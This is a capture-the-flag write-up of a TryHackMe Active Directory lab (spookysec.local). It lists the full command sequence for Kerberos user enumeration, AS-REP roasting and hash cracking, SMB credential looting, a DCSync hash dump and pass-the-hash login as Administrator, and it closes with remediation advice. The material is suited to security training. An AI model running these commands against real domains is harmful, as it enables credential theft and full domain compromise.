# Attacktive Directory

- *Platform:* TryHackMe
- *Category:* Active Directory
- *Difficulty:* Medium
- *Topics:* Kerberos User Enumeration, AS-REP Roasting, SMB Enumeration, DCSync, Pass-the-Hash

---

## 🎯 Objective
Enumerate an Active Directory domain (spookysec.local), obtain initial user credentials without passwords via Kerberos misconfigurations, escalate through SMB shares, dump domain hashes via DCSync, and log in as Domain Administrator.

---

## 🔍 1. Enumeration
- *Domain:* spookysec.local
- *Domain Controller:* <TARGET_IP>
- Key services: Kerberos (88), LDAP (389), SMB (445), WinRM (5985)

---

## 💥 2. Exploitation Chain

### Step 1: Kerberos User Enumeration (kerbrute)
bash
./kerbrute_linux_amd64 userenum --dc <TARGET_IP> -d spookysec.local userlist.txt


*Valid Users Found:*
- svc-admin
- backup

---

### Step 2: AS-REP Roasting
Checked for accounts with Kerberos pre-authentication disabled:
bash
impacket-GetNPUsers spookysec.local/ -dc-ip <TARGET_IP> -usersfile userlist.txt -format hashcat -outputfile asrep_hashes.txt -no-pass


Cracked the $krb5asrep$ hash for svc-admin:
bash
john --format=krb5asrep --wordlist=/usr/share/wordlists/rockyou.txt asrep_hashes.txt


*Result:* Obtained svc-admin password.

---

### Step 3: SMB Share Enumeration
Listed SMB shares with the new credentials:
bash
smbclient -L //<TARGET_IP>/ -U svc-admin%<PASSWORD>


Connected to the backup share:
bash
smbclient //<TARGET_IP>/backup -U svc-admin%<PASSWORD>


Downloaded backup_credentials.txt and decoded Base64 contents:
bash
base64 -d backup_credentials.txt


*Result:* Credentials for the backup user.

---

### Step 4: DCSync Attack
The backup account had Directory Replication permissions. Dumped domain NTLM hashes:
bash
python3 /opt/impacket/examples/secretsdump.py spookysec.local/backup:<PASSWORD>@<TARGET_IP> -just-dc-ntlm


Extracted the Administrator NTLM hash:
text
Administrator:500:...:<NTLM_HASH>:::


---

### Step 5: Pass-the-Hash (WinRM)
Authenticated as Administrator without knowing the plaintext password:
bash
evil-winrm -i <TARGET_IP> -u Administrator -H <NTLM_HASH>


Read the final flag from the Administrator Desktop:
powershell
type C:\Users\Administrator\Desktop\root.txt


*Flag:* THM{<REDACTED>}

---

## 🛡️ 4. Remediation
- Remove UF_DONT_REQUIRE_PREAUTH from service accounts and enforce strong passwords.
- Do not store credentials in accessible SMB shares (even Base64 encoded).
- Restrict DCSync / replication permissions to Domain Controllers only.
- Enforce least privilege and monitor for anomalous WinRM / Kerberos activity.

---

## 🧠 Key Takeaways
- Kerberos pre-auth misconfigurations allow password cracking without any authentication.
- Base64 is encoding, not encryption.
- Pass-the-Hash demonstrates why NTLM hashes must be protected as strictly as passwords.
